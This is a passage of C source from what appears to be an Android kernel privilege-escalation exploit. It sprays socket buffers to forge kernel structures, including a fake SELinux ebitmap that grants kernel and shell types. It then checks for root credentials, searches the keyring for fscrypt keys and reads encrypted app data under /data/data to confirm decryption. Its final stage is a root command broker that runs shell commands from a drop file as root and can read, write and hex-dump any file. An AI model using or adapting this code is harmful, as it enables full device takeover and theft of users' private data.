    *(uint64_t *)(pg + S6_MAGIC_L + 8) = S6_MAGIC_L2_VAL;
    *(uint64_t *)(pg + S6_MAGIC_R) = 0x1111111111111111ULL;
    *(uint64_t *)(pg + S6_MAGIC_R + 8) = S6_MAGIC_R2_VAL;
    *(uint64_t *)(pg + S6_MAGIC_Z) = S6_MAGIC_Z_VAL;
    *(uint64_t *)(pg + S6_MAGIC_Z + 8) = S6_MAGIC_Z2_VAL;
    /* stage 6d: fresh W1/W1b/W2 locks + fake ebitmap_node */
    s3_put_lock(pg, S, S6D_W1_SLOT, 0, 0);
    s3_put_lock(pg, S, S6D_W1B_SLOT, 0, 0);
    s3_put_lock(pg, S, S6D_W2_SLOT, 0, 0);
    s3_put_lock(pg, S, S6E_LOCK_SLOT, 0, 0);
    {
        uint8_t *e = pg + S6D_EBM_OFF;
        memset(e, 0, 0x40);
        *(uint64_t *)(e + 0x08) = 1ULL << (X27_TYPE_KERNEL - S6D_STARTBIT);
        *(uint64_t *)(e + 0x08 + 8 * 5) =
            1ULL << (X27_TYPE_SHELL - S6D_STARTBIT - 5 * 64);
        *(uint64_t *)(e + 0x38) = S6D_STARTBIT;
    }
}

static int s6_peek_fd(int fd, uint8_t *buf) {
    ssize_t n = recv(fd, buf, SPRAY_LEN, MSG_PEEK | MSG_DONTWAIT);
    return (n == (ssize_t)SPRAY_LEN) ? 0 : -1;
}

/* find the burst/spray socket whose skb data is the S page (object 0 of the
 * order-3 slab).  All payloads carry (RC_MAGIC, S), so discriminate on the
 * kernel-written word at chk_off != neq. */
static int s6_find_s_sock(uint64_t S, uint32_t chk_off, uint64_t neq) {
    uint8_t *buf = malloc(SPRAY_LEN);
    if (!buf) return -1;
    int found = -1;
    for (int pass = 0; pass < 2 && found < 0; pass++) {
        int ns = pass ? g_spray_socks : g_burst_socks;
        for (int i = 0; i < ns; i++) {
            int fd = pass ? g_sv[i][1] : g_bv[i][1];
            if (s6_peek_fd(fd, buf)) continue;
            if (*(uint64_t *)(buf + RC_MAGIC_OFF) != RC_MAGIC_VAL) continue;
            if (*(uint64_t *)(buf + RC_MAGIC_OFF + 8) != S) continue;
            uint64_t v = *(uint64_t *)(buf + chk_off);
            if (v == neq) continue;
            found = fd;
            printf("[s6] S socket %s[%d] fd=%d chk[%#x]=%#llx\n",
                   pass ? "spray" : "burst", i, fd, chk_off,
                   (unsigned long long)v);
            fflush(stdout);
            break;
        }
    }
    free(buf);
    return found;
}

static int s6_read_bootid(uint8_t raw[16]) {
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
    if (fd < 0) return -1;
    char b[128];
    int n = (int)read(fd, b, sizeof b - 1);
    close(fd);
    if (n <= 0) return -1;
    b[n] = 0;
    int nib = 0;
    uint8_t cur = 0;
    for (int i = 0; i < n && nib < 32; i++) {
        char c = b[i];
        int v;
        if (c == '-' || c == '\n' || c == '\r' || c == ' ') continue;
        if (c >= '0' && c <= '9') v = c - '0';
        else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
        else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
        else return -1;
        if ((nib & 1) == 0) cur = (uint8_t)(v << 4);
        else raw[nib >> 1] = (uint8_t)(cur | v);
        nib++;
    }
    return (nib == 32) ? 0 : -1;
}

static uint64_t s6_le64(const uint8_t *p) {
    uint64_t v = 0;
    for (int i = 7; i >= 0; i--) v = (v << 8) | p[i];
    return v;
}

/* ---- stage 7 T-side helpers (run on carrier root thread) ---------------- */
static void s7_t_probes(struct s7_probe_res out[3]) {
    for (int i = 0; i < 3; i++) {
        struct s7_probe_res *r = &out[i];
        memset(r, 0, sizeof *r);
        errno = 0;
        if (i == 0) {
            int fd = open(g_s7_paths[i], O_RDONLY);
            if (fd < 0) { r->ret = -1; r->err = errno; continue; }
            r->ret = 0;
            ssize_t n = read(fd, r->buf, sizeof(r->buf) - 1);
            if (n < 0) { r->len = -1; r->err = errno; }
            else { r->len = (int)n; r->buf[n] = 0; }
            close(fd);
        } else {
            DIR *d = opendir(g_s7_paths[i]);
            if (!d) { r->ret = -1; r->err = errno; continue; }
            r->ret = 0;
            int off = 0, cnt = 0;
            struct dirent *de;
            while ((de = readdir(d)) != NULL && cnt < 8) {
                int m = snprintf(r->buf + off, sizeof(r->buf) - (size_t)off,
                                 "%s%s", cnt ? "," : "", de->d_name);
                if (m > 0) off += m;
                if (off >= (int)sizeof(r->buf) - 1) break;
                cnt++;
            }
            r->len = cnt;
            closedir(d);
        }
    }
}

/* heuristic: does a file head look like plaintext (text or SQLite header)?
 * Without the fscrypt key a CE file cannot be decrypted/read at all. */
static int s7_bytes_plain(const uint8_t *b, int n) {
    if (n <= 0) return 0;
    if (n >= 15 && memcmp(b, "SQLite format 3", 15) == 0) return 1;
    int pr = 0;
    for (int i = 0; i < n; i++) {
        unsigned char c = b[i];
        if ((c >= 0x20 && c < 0x7f) || c == '\n' || c == '\r' || c == '\t')
            pr++;
    }
    return pr * 10 >= n * 8;
}

static int s7_ce_walk(struct s7_probe_res *r, char *pathout, size_t psz,
                      int *plain, const char *dir, int depth, int *budget) {
    if (depth > 3 || *budget <= 0) return 0;
    DIR *d = opendir(dir);
    if (!d) {
        if (!r->err) r->err = errno;
        return 0;
    }
    struct dirent *de;
    int found = 0;
    while (!found && (de = readdir(d)) != NULL) {
        if (!strcmp(de->d_name, ".") || !strcmp(de->d_name, "..")) continue;
        if (--*budget <= 0) break;
        char fp[512];
        if (snprintf(fp, sizeof fp, "%s/%s", dir, de->d_name) >=
            (int)sizeof fp)
            continue;
        struct stat st;
        if (lstat(fp, &st) != 0) continue;
        if (S_ISDIR(st.st_mode)) {
            found = s7_ce_walk(r, pathout, psz, plain, fp, depth + 1, budget);
        } else if (S_ISREG(st.st_mode)) {
            errno = 0;
            int fd = open(fp, O_RDONLY | O_CLOEXEC);
            if (fd < 0) {
                r->ret = -1;
                r->err = errno;
                continue;
            }
            uint8_t tb[64];
            ssize_t n = read(fd, tb, sizeof tb);
            int re = errno;
            close(fd);
            if (n <= 0) {
                if (n < 0) { r->ret = -1; r->err = re; }
                continue;
            }
            r->ret = 0;
            r->len = (int)n;
            *plain = s7_bytes_plain(tb, (int)n);
            int k = 0;
            r->buf[0] = 0;
            for (int j = 0; j < (int)n && j < 32; j++)
                k += snprintf(r->buf + k, sizeof(r->buf) - (size_t)k, "%02x",
                              tb[j]);
            if (pathout && psz) snprintf(pathout, psz, "%s", fp);
            found = 1;
        }
    }
    closedir(d);
    return found;
}

/* find the first readable regular file under /data/data and record its head */
static void s7_t_ce_probe(struct s7_probe_res *r, char *pathout, size_t psz,
                          int *plain) {
    memset(r, 0, sizeof *r);
    r->ret = -1;
    *plain = 0;
    if (pathout && psz) pathout[0] = 0;
    DIR *d = opendir("/data/data");
    if (!d) { r->err = errno; return; }
    struct dirent *de;
    int pkg = 0, last_err = 0, found = 0;
    while (!found && (de = readdir(d)) != NULL && pkg < 8) {
        if (!strcmp(de->d_name, ".") || !strcmp(de->d_name, "..")) continue;
        char pdir[320];
        if (snprintf(pdir, sizeof pdir, "/data/data/%s", de->d_name) >=
            (int)sizeof pdir)
            continue;
        int budget = 48;
        r->ret = -1;
        r->err = 0;
        found = s7_ce_walk(r, pathout, psz, plain, pdir, 0, &budget);
        if (!found) {
            if (r->err) last_err = r->err;
            r->err = 0;
            r->ret = -1;
        }
        pkg++;
    }
    closedir(d);
    if (!found) {
        r->ret = -1;
        r->err = last_err ? last_err : ENOENT;
    }
}

/* unambiguous capability probe: setgroups always calls ns_capable(CAP_SETGID)
 * regardless of whether the uid/gid is unchanged (unlike setuid(0)). */
static void s7_cap_probe(int slot) {
    errno = 0;
    long r = syscall(__NR_setgroups, 0, NULL);
    int e = errno;
    if (slot >= 0 && slot < 3) {
        g_s7_sg_ret[slot] = (int)r;
        g_s7_sg_err[slot] = (r < 0) ? e : 0;
    }
}

static void s7_t_keyprep(void) {
    /* capability probe BEFORE the first /data open (pre-permissive test) */
    s7_cap_probe(0);
    /* baseline probes with root creds but WITHOUT fscrypt keys */
    s7_t_probes(g_s7_pre);
    s7_t_ce_probe(&g_s7_ce_pre, g_s7_ce_pre_path, sizeof g_s7_ce_pre_path,
                  &g_s7_ce_pre_plain);
    s7_cap_probe(1);
    errno = 0;
    long j = syscall(__NR_keyctl, 1 /*JOIN_SESSION_KEYRING*/, 0, 0, 0, 0);
    int je = errno;
    errno = 0;
    long k2 = syscall(__NR_keyctl, 0 /*GET_KEYRING_ID*/, -3, 0, 0, 0);
    int k2e = errno;
    errno = 0;
    long sp = syscall(__NR_keyctl, 5 /*SETPERM*/, k2, 0x3f3f3f3fL, 0, 0);
    int spe = errno;
    g_s7_k2 = (int)k2;
    int n = g_s7_n;
    for (int i = 0; i < n && i < S7_MAX_KEY; i++) {
        char d[192];
        memset(d, 0, sizeof d);
        errno = 0;
        long dr = syscall(__NR_keyctl, 6 /*DESCRIBE*/, (long)g_s7_ser[i],
                          (long)d, (long)(sizeof(d) - 1), 0);
        g_s7_drc[i] = (int)dr;
        g_s7_derr[i] = (dr < 0) ? errno : 0;
        g_s7_type[i][0] = 0;
        g_s7_desc[i][0] = 0;
        if (dr >= 0) {
            char *p1 = strchr(d, ';');
            char *p2 = p1 ? strchr(p1 + 1, ';') : NULL;
            char *p3 = p2 ? strchr(p2 + 1, ';') : NULL;
            char *p4 = p3 ? strchr(p3 + 1, ';') : NULL;
            if (p1) {
                size_t tl = (size_t)(p1 - d);
                if (tl > 31) tl = 31;
                memcpy(g_s7_type[i], d, tl);
                g_s7_type[i][tl] = 0;
            }
            if (p4 && p4[1]) {
                strncpy(g_s7_desc[i], p4 + 1, sizeof(g_s7_desc[i]) - 1);
                g_s7_desc[i][sizeof(g_s7_desc[i]) - 1] = 0;
            }
        }
    }
    printf("[s7] T keyprep join=%ld/%d k2=%ld/%d setperm=%ld/%d n=%d "
           "sgpre=%d/%d sgpost=%d/%d t=%llums\n",
           j, je, k2, k2e, sp, spe, n,
           g_s7_sg_ret[0], g_s7_sg_err[0], g_s7_sg_ret[1], g_s7_sg_err[1],
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
}

static void s7_t_verify(void) {
    g_s7_uid = (int)syscall(__NR_getuid);
    g_s7_euid = (int)syscall(__NR_geteuid);
    g_s7_gid = (int)syscall(__NR_getgid);
    memset(g_s7_ctx, 0, sizeof g_s7_ctx);
    /* thread-self: T's own SELinux context (T is a thread of the main
     * process; /proc/self/attr/current reports the thread-group leader) */
    int cfd = open("/proc/thread-self/attr/current", O_RDONLY);
    if (cfd >= 0) {
        int n = (int)read(cfd, g_s7_ctx, sizeof(g_s7_ctx) - 1);
        if (n > 0) g_s7_ctx[n] = 0;
        close(cfd);
    }
    errno = 0;
    long ms = syscall(__NR_keyctl, 0 /*GET_KEYRING_ID*/, -3, 0, 0, 0);
    int mse = errno;
    g_s7_t_sess = (int)ms;
    g_s7_t_read_n = -2;
    g_s7_t_childn = 0;
    if (ms >= 0) {
        int32_t ids[S7_MAX_KEY];
        memset(ids, 0, sizeof ids);
        long n = syscall(__NR_keyctl, 11 /*READ*/, ms, (long)ids, sizeof ids, 0);
        g_s7_t_read_n = (int)n;
        if (n > 0 && (n % 4) == 0) {
            int cnt = (int)(n / 4);
            if (cnt > S7_MAX_KEY) cnt = S7_MAX_KEY;
            g_s7_t_childn = cnt;
            for (int i = 0; i < cnt; i++) g_s7_t_child[i] = ids[i];
        }
    }
    errno = 0;
    long fsu = syscall(__NR_setfsuid, -1);
    g_s7_fsuid = (fsu >= 0) ? (int)fsu : -(int)errno;
    {
        uint32_t hdr[2] = { 0x20080522u, 0 };
        uint32_t data[6] = { 0 };
        if (syscall(__NR_capget, hdr, data) == 0) {
            g_s7_capeff0 = data[0];
            g_s7_capeff1 = data[3];
        }
    }
    /* deferred from the waiter thread: now the permissive map is in place,
     * setuid(0) exercises prepare_creds/HKIP (pid==0) with a fresh avc node */
    errno = 0;
    long su = syscall(__NR_setuid, 0);
    g_s7_suid_ret = (int)su;
    g_s7_suid_err = (su < 0) ? errno : 0;
    s7_cap_probe(2);
    {
        static const char *const td[3] = {
            "bf99bb72f48ab5ad", "803049059f042f8d", "9bb69a6a3afad1ab"
        };
        char kd[64];
        for (int i = 0; i < 3; i++) {
            snprintf(kd, sizeof kd, "fscrypt:%s", td[i]);
            errno = 0;
            long sr = syscall(__NR_keyctl, 10 /*SEARCH*/, -3, (long)"logon",
                              (long)kd, 0);
            g_s7_t_search[i] = (int)sr;
            g_s7_t_search_err[i] = (sr < 0) ? errno : 0;
        }
        errno = 0;
        long sr3 = syscall(__NR_keyctl, 10, -3, (long)"keyring",
                           (long)"fscrypt", 0);
        g_s7_t_search[3] = (int)sr3;
        g_s7_t_search_err[3] = (sr3 < 0) ? errno : 0;
    }
#ifdef __NR_request_key
    errno = 0;
    long rq = syscall(__NR_request_key, (long)"logon",
                      (long)"fscrypt:bf99bb72f48ab5ad", 0, 0);
#else
    long rq = -999;
#endif
    g_s7_rq = (int)rq;
    g_s7_rq_err = (rq < 0) ? errno : 0;
    s7_t_probes(g_s7_post);
    s7_t_ce_probe(&g_s7_ce_post, g_s7_ce_post_path, sizeof g_s7_ce_post_path,
                  &g_s7_ce_post_plain);
    printf("[s7] T verify uid=%d euid=%d gid=%d fsuid=%d capeff=%08x%08x "
           "setuid0=%d/%d sg2=%d/%d ctx='%s' sess=%d/%d readn=%d childn=%d "
           "t=%llums\n",
           g_s7_uid, g_s7_euid, g_s7_gid, g_s7_fsuid,
           (unsigned)g_s7_capeff1, (unsigned)g_s7_capeff0,
           g_s7_suid_ret, g_s7_suid_err, g_s7_sg_ret[2], g_s7_sg_err[2],
           g_s7_ctx, (int)ms, mse, g_s7_t_read_n, g_s7_t_childn,
           (unsigned long long)(now_ms() - g_t0));
    printf("[s7] T tsearch ring=%d/%d logon[bf99]=%d/%d [8030]=%d/%d "
           "[9bb6]=%d/%d reqkey=%d/%d\n",
           g_s7_t_search[3], g_s7_t_search_err[3],
           g_s7_t_search[0], g_s7_t_search_err[0],
           g_s7_t_search[1], g_s7_t_search_err[1],
           g_s7_t_search[2], g_s7_t_search_err[2],
           g_s7_rq, g_s7_rq_err);
    fflush(stdout);
}

/* ---- stage 8: root broker (T executes, host/shell drives via file mailbox) --
 * Protocol: host writes one command line into /data/local/tmp/ghost_cmd;
 * T (root creds, kernel domain permissive) executes it and atomically
 * replaces /data/local/tmp/ghost_out (mode 0666) with the result.
 * Native commands never fork/exec; "exec/forktest/exectest" fork a child
 * that stays parked (never exits) to test the HKIP prepare_creds gate. */
#define BK_CMD_PATH "/data/local/tmp/ghost_cmd"
#define BK_OUT_PATH "/data/local/tmp/ghost_out"
#define BK_TMP_PATH "/data/local/tmp/ghost_out.tmp"
#define BK_DONE_PATH "/data/local/tmp/ghost_done"
#define BK_EXEC_OUT "/data/local/tmp/ghost_tmp"
#define BK_BUF_SZ   (256u * 1024u)

static uint8_t g_bk_buf[BK_BUF_SZ];
static size_t g_bk_olen;
static char g_bk_line[4096];

static int bk_wr_all(int fd, const void *buf, size_t n) {
    const uint8_t *p = (const uint8_t *)buf;
    while (n) {
        ssize_t r = write(fd, p, n);
        if (r < 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        if (r == 0) return -1;
        p += r;
        n -= (size_t)r;
    }
    return 0;
}

static void bko(const char *fmt, ...) {
    if (g_bk_olen >= BK_BUF_SZ - 1) return;
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf((char *)g_bk_buf + g_bk_olen, BK_BUF_SZ - g_bk_olen,
                      fmt, ap);
    va_end(ap);
    if (n > 0) {
        g_bk_olen += (size_t)n;
        if (g_bk_olen > BK_BUF_SZ - 1) g_bk_olen = BK_BUF_SZ - 1;
    }
}

static void bko_mem(const void *p, size_t n) {
    if (g_bk_olen >= BK_BUF_SZ - 1) return;
    size_t room = BK_BUF_SZ - 1 - g_bk_olen;
    if (n > room) n = room;
    memcpy(g_bk_buf + g_bk_olen, p, n);
    g_bk_olen += n;
}

static void bk_flush_out(void) {
    int fd = open(BK_TMP_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
    if (fd < 0) return;
    fchmod(fd, 0666);
    bk_wr_all(fd, g_bk_buf, g_bk_olen);
    close(fd);
    if (rename(BK_TMP_PATH, BK_OUT_PATH) != 0) {
        int fd2 = open(BK_OUT_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC,
                       0666);
        if (fd2 >= 0) {
            fchmod(fd2, 0666);
            bk_wr_all(fd2, g_bk_buf, g_bk_olen);
            close(fd2);
        }
        unlink(BK_TMP_PATH);
    }
}

static int bk_finish(void) {
    if (g_bk_olen == 0) bko("ok\n");
    bk_flush_out();
    return 0;
}

static void bk_cat(const char *path) {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) { bko("ERR open errno=%d\n", errno); return; }
    uint8_t tmp[8192];
    size_t total = 0;
    for (;;) {
        ssize_t r = read(fd, tmp, sizeof tmp);
        if (r < 0) {
            if (errno == EINTR) continue;
            bko("\nERR read errno=%d after %zu\n", errno, total);
            break;
        }
        if (r == 0) break;
        size_t room = (BK_BUF_SZ - 1 > g_bk_olen) ? BK_BUF_SZ - 1 - g_bk_olen : 0;
        size_t take = (size_t)r <= room ? (size_t)r : room;
        bko_mem(tmp, take);
        total += take;
        if (take < (size_t)r || room == 0) {
            bko("\n[truncated at %zu bytes]\n", total);
            break;
        }
    }
    close(fd);
}

static void bk_hex(const char *path, long off, long len) {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) { bko("ERR open errno=%d\n", errno); return; }
    if (off > 0) lseek(fd, (off_t)off, SEEK_SET);
    if (len <= 0 || len > 65536) len = 256;
    uint8_t tmp[4096];
    long done = 0;
    while (done < len) {
        ssize_t r = read(fd, tmp, sizeof tmp);
        if (r < 0) { bko("ERR read errno=%d\n", errno); break; }
        if (r == 0) break;
        for (ssize_t i = 0; i < r && done < len; i++, done++) {
            if ((done % 16) == 0) bko("%08lx: ", off + done);
            bko("%02x ", tmp[i]);
            if ((done % 16) == 15 || done + 1 == len || i + 1 == r)
                bko("\n");
        }
    }
    close(fd);
}

static void bk_ls(const char *path) {
    DIR *d = opendir(path);
    if (!d) { bko("ERR opendir errno=%d\n", errno); return; }
    struct dirent *de;
    int n = 0;
    while ((de = readdir(d)) != NULL) {
        bko("%s\n", de->d_name);
        n++;
        if (g_bk_olen > BK_BUF_SZ - 1024) break;
    }
    closedir(d);
    if (n == 0) bko("(empty)\n");
}

static void bk_stat(const char *path) {
    struct stat st;
    if (stat(path, &st) < 0) { bko("ERR stat errno=%d\n", errno); return; }
    bko("mode=%o uid=%u gid=%u size=%lld mtime=%lld dev=%u ino=%llu\n",
        (unsigned)(st.st_mode & 07777), (unsigned)st.st_uid, (unsigned)st.st_gid,
        (long long)st.st_size, (long long)st.st_mtime, (unsigned)st.st_dev,
        (unsigned long long)st.st_ino);
}

static const char *bk_next_tok(const char *s, char *tok, size_t tk, const char **rest) {
    while (*s == ' ' || *s == '\t') s++;
    if (!*s) { if (tok && tk) tok[0] = 0; if (rest) *rest = s; return NULL; }
    const char *b = s;
    while (*s && *s != ' ' && *s != '\t') s++;
    size_t n = (size_t)(s - b);
    if (tok && tk) {
        if (n >= tk) n = tk - 1;
        memcpy(tok, b, n);
        tok[n] = 0;
    }
    if (rest) *rest = s;
    return b;
}

static void bk_write_text(const char *path, const char *text, int append) {
    int fl = O_WRONLY | O_CREAT | O_CLOEXEC | (append ? O_APPEND : O_TRUNC);
    int fd = open(path, fl, 0644);
    if (fd < 0) { bko("ERR open errno=%d\n", errno); return; }
    size_t n = strlen(text);
    int r = bk_wr_all(fd, text, n);
    int e = errno;
    close(fd);
    if (r) bko("ERR write errno=%d\n", e);
    else bko("ok n=%zu\n", n);
}

static void bk_write_hex(const char *path, const char *hex) {
    size_t hl = strlen(hex);
    uint8_t *tmp = malloc(hl / 2 + 1);
    if (!tmp) { bko("ERR nomem\n"); return; }
    size_t n = 0;
    for (size_t i = 0; i + 1 < hl; ) {
        while (hex[i] == ' ') i++;
        if (i + 1 >= hl) break;
        int hi = -1, lo = -1;
        char c;
        c = hex[i]; hi = (c >= '0' && c <= '9') ? c - '0' : (c >= 'a' && c <= 'f') ? c - 'a' + 10 : (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
        c = hex[i + 1]; lo = (c >= '0' && c <= '9') ? c - '0' : (c >= 'a' && c <= 'f') ? c - 'a' + 10 : (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
        if (hi < 0 || lo < 0) { free(tmp); bko("ERR bad hex at %zu\n", i); return; }
        tmp[n++] = (uint8_t)((hi << 4) | lo);
        i += 2;
    }
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd < 0) { free(tmp); bko("ERR open errno=%d\n", errno); return; }
    int r = bk_wr_all(fd, tmp, n);
    int e = errno;
    close(fd);
    free(tmp);
    if (r) bko("ERR write errno=%d\n", e);
    else bko("ok n=%zu\n", n);
}

static void bk_probe(void) {
    static const char *pl[] = {
        "/proc/kallsyms", "/proc/sys/kernel/kptr_restrict",
        "/proc/sys/kernel/dmesg_restrict", "/dev/kmsg", "/proc/version",
        "/sys/fs/selinux/enforce", "/sys/fs/selinux/policy",
        "/sys/kernel/vmcoreinfo", "/data/adb", "/data/local/tmp",
        "/data/data", "/data/system/packages.xml"
    };
    for (unsigned i = 0; i < sizeof(pl) / sizeof(pl[0]); i++) {
        errno = 0;
        int fd = open(pl[i], O_RDONLY | O_CLOEXEC);
        int e = errno;
        int r = -1;
        char hex[32] = "";
        if (fd >= 0) {
            uint8_t tb[8];
            r = (int)read(fd, tb, sizeof tb);
            int k = 0;
            for (int j = 0; j < r && j < 8; j++)
                k += snprintf(hex + k, sizeof(hex) - (size_t)k, "%02x", tb[j]);
            close(fd);
        }
        bko("%-34s fd=%d err=%d read=%d %s\n", pl[i], fd, e, r, hex);
    }
}

/* CE/fscrypt functional test: recursively walk the first packages under
 * /data/data (bounded depth/entries), open regular files (not the dirs
 * themselves - that used to yield EISDIR), read their head and report
 * whether the bytes are plaintext.  With the fscrypt keys linked into T's
 * session keyring the CE files decrypt and names show up in plaintext. */
struct bk_cstat {
    int dirs, files, read_ok, read_err, plain, shown;
};

static void bk_cwalk(const char *dir, int depth, struct bk_cstat *cs) {
    if (depth > 3 || cs->dirs > 400 || cs->files > 400) return;
    DIR *d = opendir(dir);
    if (!d) {
        if (depth == 0 && cs->shown < 8) {
            bko("PKG %s opendir_err=%d\n", dir, errno);
            cs->shown++;
        }
        return;
    }
    cs->dirs++;
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
        if (!strcmp(de->d_name, ".") || !strcmp(de->d_name, "..")) continue;
        char fp[512];
        if (snprintf(fp, sizeof fp, "%s/%s", dir, de->d_name) >=
            (int)sizeof fp)
            continue;
        struct stat st;
        if (lstat(fp, &st) != 0) continue;
        if (S_ISDIR(st.st_mode)) {
            if (depth < 3) bk_cwalk(fp, depth + 1, cs);
            continue;
        }
        if (!S_ISREG(st.st_mode)) continue;
        cs->files++;
        if (cs->read_ok + cs->read_err >= 24) continue; /* bound output */
        errno = 0;
        int fd = open(fp, O_RDONLY | O_CLOEXEC);
        if (fd < 0) {
            cs->read_err++;
            bko("READ %s open_err=%d\n", fp, errno);
            continue;
        }
        uint8_t tb[64];
        ssize_t n = read(fd, tb, sizeof tb);
        int re = errno;
        close(fd);
        if (n <= 0) {
            cs->read_err++;
            bko("READ %s rd=%zd err=%d\n", fp, n, n < 0 ? re : 0);
            continue;
        }
        int pl = s7_bytes_plain(tb, (int)n);
        cs->read_ok++;
        if (pl) cs->plain++;
        bko("READ %s sz=%lld rd=%zd hex=", fp, (long long)st.st_size, n);
        for (int j = 0; j < (int)n && j < 16; j++) bko("%02x", tb[j]);
        bko(" %s\n", pl ? "PLAINTEXT" : "BINARY");
    }
    closedir(d);
}

static void bk_ctest(void) {
    DIR *d = opendir("/data/data");
    if (!d) { bko("ERR opendir /data/data errno=%d\n", errno); return; }
    struct bk_cstat cs;
    memset(&cs, 0, sizeof cs);
    struct dirent *de;
    int pkgs = 0;
    while ((de = readdir(d)) != NULL && pkgs < 8) {
        if (!strcmp(de->d_name, ".") || !strcmp(de->d_name, "..")) continue;
        char pdir[320];
        if (snprintf(pdir, sizeof pdir, "/data/data/%s", de->d_name) >=
            (int)sizeof pdir)
            continue;
        bko("PKG %s\n", de->d_name);
        bk_cwalk(pdir, 0, &cs);
        pkgs++;
    }
    closedir(d);
    int ok = (cs.read_ok > 0 && cs.plain > 0);
    bko("ctest done pkgs=%d dirs=%d files=%d read_ok=%d read_err=%d "
        "plain=%d => FSC_%s\n",
        pkgs, cs.dirs, cs.files, cs.read_ok, cs.read_err, cs.plain,
        ok ? "DECRYPT_OK" : "DECRYPT_FAIL");
}

static void bk_forktest(void) {
    errno = 0;
    pid_t c = fork();
    int e = errno;
    if (c == 0) {
        char b[192];
        int n = snprintf(b, sizeof b,
                         "child pid=%d uid=%d euid=%d gid=%d tid=%d\n",
                         (int)getpid(), (int)getuid(), (int)geteuid(),
                         (int)getgid(), (int)syscall(__NR_gettid));
        int fd = open("/data/local/tmp/fork_child.txt",
                      O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
        if (fd >= 0) { if (write(fd, b, (size_t)n) < 0) {} close(fd); }
        char ctx[64] = "";
        int cf = open("/proc/thread-self/attr/current", O_RDONLY | O_CLOEXEC);
        if (cf >= 0) {
            int r = (int)read(cf, ctx, sizeof(ctx) - 1);
            if (r > 0) ctx[r] = 0;
            close(cf);
        }
        fd = open("/data/local/tmp/fork_child.txt",
                  O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
        if (fd >= 0) {
            char b2[160];
            int n2 = snprintf(b2, sizeof b2, "child ctx='%s'\n", ctx);
            if (write(fd, b2, (size_t)n2) < 0) {}
            close(fd);
        }
        for (;;) pause();
    }
    bko("fork=%d errno=%d\n", (int)c, e);
}

static void bk_exectest(void) {
    errno = 0;
    pid_t c = fork();
    int e = errno;
    if (c == 0) {
        int fd = open("/data/local/tmp/exec_child.txt",
                      O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
        if (fd >= 0) {
            fchmod(fd, 0666);
            if (dup2(fd, 1) < 0) {}
            if (dup2(fd, 2) < 0) {}
            if (fd > 2) close(fd);
        }
        static char *const argv[] = {
            "sh", "-c",
            "id; echo EXEC_RC=$?; echo EXEC_PID=$$; sleep 100000",
            NULL
        };
        static char *const envp[] = {
            "PATH=/sbin:/system/bin:/system/xbin", NULL
        };
        execve("/system/bin/sh", argv, envp);
        int ee = errno;
        char b[96];
        int n = snprintf(b, sizeof b, "EXECVE_ERR=%d\n", ee);
        if (write(1, b, (size_t)n) < 0) {}
        if (write(2, b, (size_t)n) < 0) {}
        for (;;) pause();
    }
    bko("exec fork=%d errno=%d (see /data/local/tmp/exec_child.txt)\n", (int)c, e);
}

/* generic "exec <sh command...>": child runs sh -c, writes stdout/err to
 * BK_EXEC_OUT, writes __RC to BK_DONE_PATH and exits.  T reaps finished
 * children in s7_t_loop (bk_reap), so no zombie/parks accumulate. */
static void bk_exec_cmd(const char *cmdline) {
    unlink(BK_DONE_PATH);
    errno = 0;
    pid_t c = fork();
    int e = errno;
    if (c == 0) {
        int fd = open(BK_EXEC_OUT, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC,
                      0666);
        if (fd >= 0) {
            fchmod(fd, 0666);
            if (dup2(fd, 1) < 0) {}
            if (dup2(fd, 2) < 0) {}
            if (fd > 2) close(fd);
        }
        char script[4608];
        int sn = snprintf(script, sizeof script,
                          "%s; echo __RC=$? > %s", cmdline, BK_DONE_PATH);
        if (sn < 0 || (size_t)sn >= sizeof script) {
            static const char m[] = "ERR exec cmdline too long\n";
            if (write(1, m, sizeof m - 1) < 0) {}
            if (write(2, m, sizeof m - 1) < 0) {}
            _exit(2);
        }
        static char *const envp[] = {
            "PATH=/sbin:/system/bin:/system/xbin", NULL
        };
        char *argv[] = { "sh", "-c", script, NULL };
        execve("/system/bin/sh", argv, envp);
        int ee = errno;
        char b[96];
        int n = snprintf(b, sizeof b, "EXECVE_ERR=%d\n", ee);
        if (write(1, b, (size_t)n) < 0) {}
        if (write(2, b, (size_t)n) < 0) {}
        _exit(127);
    }
    bko("exec fork=%d errno=%d out=%s done=%s (child exits when done)\n",
        (int)c, e, BK_EXEC_OUT, BK_DONE_PATH);
}

/* reap any finished children of T (exec / killed forktest/exectest kids) */
static void bk_reap(void) {
    int st;
    pid_t p;
    while ((p = waitpid(-1, &st, WNOHANG)) > 0) {
        printf("[bk] reap pid=%d status=%#x t=%llums\n", (int)p, st,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
    }
}

static void bk_status_field(const char *buf, const char *key, char *out,
                            size_t osz, int first_tok) {
    out[0] = 0;
    const char *p = strstr(buf, key);
    if (!p) return;
    p += strlen(key);
    while (*p == ' ' || *p == '\t') p++;
    size_t i = 0;
    while (*p && *p != '\n' && *p != '\r' &&
           (!first_tok || (*p != ' ' && *p != '\t')) && i + 1 < osz)
        out[i++] = *p++;
    out[i] = 0;
}

/* list processes visible from T: /proc/<pid>/status (name/state/ppid/uid)
 * + cmdline (NUL-joined args).  Needs root creds + permissive /proc access. */
static void bk_ps(void) {
    DIR *d = opendir("/proc");
    if (!d) { bko("ERR opendir /proc errno=%d\n", errno); return; }
    bko("self tgid=%d tid=%d kpid=0\n", (int)getpid(),
        (int)syscall(__NR_gettid));
    struct dirent *de;
    int n = 0;
    while ((de = readdir(d)) != NULL) {
